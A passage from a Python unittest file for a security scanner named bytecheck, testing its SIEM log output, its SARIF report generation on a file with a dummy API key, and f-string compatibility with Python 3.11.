            with open(os.path.join(bundle_dir, "custom_rules.json"), "w", encoding="utf-8") as f:
                json.dump([], f)

            app_dir = os.path.join(td, "app")
            os.makedirs(app_dir)
            with open(os.path.join(app_dir, "index.js"), "w", encoding="utf-8") as f:
                f.write("console.log('clean');\n")

            siem_log = os.path.join(td, "logs", "bytecheck_siem.jsonl")
            res = subprocess.run(
                [sys.executable, script_path, app_dir, "--policy-bundle", bundle_dir, "--siem-log", siem_log, "--no-pdf", "--no-html", "--no-crosswalk"],
                capture_output=True, text=True, timeout=30
            )
            self.assertEqual(res.returncode, 0, res.stdout + res.stderr)
            self.assertTrue(os.path.isfile(siem_log))
            with open(siem_log, "r", encoding="utf-8") as f:
                event = json.loads(f.readline())
            self.assertEqual(event["verdict"], "APPROVED")
            self.assertEqual(len(event["audit_hash"].replace("SHA256-", "")), 64)

    def test_sarif_output_generation(self):
        """Verifies --sarif generates valid SARIF 2.1.0 JSON with findings."""
        import subprocess

        script_path = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "scripts", "bytecheck.py"))
        with tempfile.TemporaryDirectory() as td:
            with open(os.path.join(td, "vuln.js"), "w", encoding="utf-8") as f:
                f.write('const OPENAI_API_KEY = "sk-1234567890abcdef1234567890abcdef";\n')

            sarif_path = os.path.join(td, "bytecheck.sarif")
            subprocess.run(
                [sys.executable, script_path, td, "--sarif", sarif_path, "--no-pdf", "--no-html", "--no-crosswalk"],
                capture_output=True, text=True, timeout=30
            )
            self.assertTrue(os.path.isfile(sarif_path))
            with open(sarif_path, "r", encoding="utf-8") as f:
                sarif = json.load(f)
            self.assertEqual(sarif["version"], "2.1.0")
            self.assertGreaterEqual(len(sarif["runs"][0]["results"]), 1)

    @unittest.skipUnless(sys.version_info >= (3, 12), "Python 3.11 natively enforces f-string syntax at compile time")
    def test_python_311_fstring_compatibility(self):
        """Ensures no f-string expression {...} contains a backslash (forbidden in Python <= 3.11 CI)."""
        import ast
        import glob

        repo_root = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
        for py_file in glob.glob(os.path.join(repo_root, "scripts", "*.py")) + glob.glob(os.path.join(repo_root, "portal", "*.py")):
            with open(py_file, "r", encoding="utf-8") as f:
                src = f.read()
            tree = ast.parse(src, filename=py_file)
            for node in ast.walk(tree):
                if isinstance(node, ast.FormattedValue):
                    seg = ast.get_source_segment(src, node) or ""
                    self.assertNotIn("\\", seg, f"Python 3.11 incompatible backslash in f-string expression in {py_file}:{node.lineno}: {seg}")

if __name__ == "__main__":
    unittest.main()
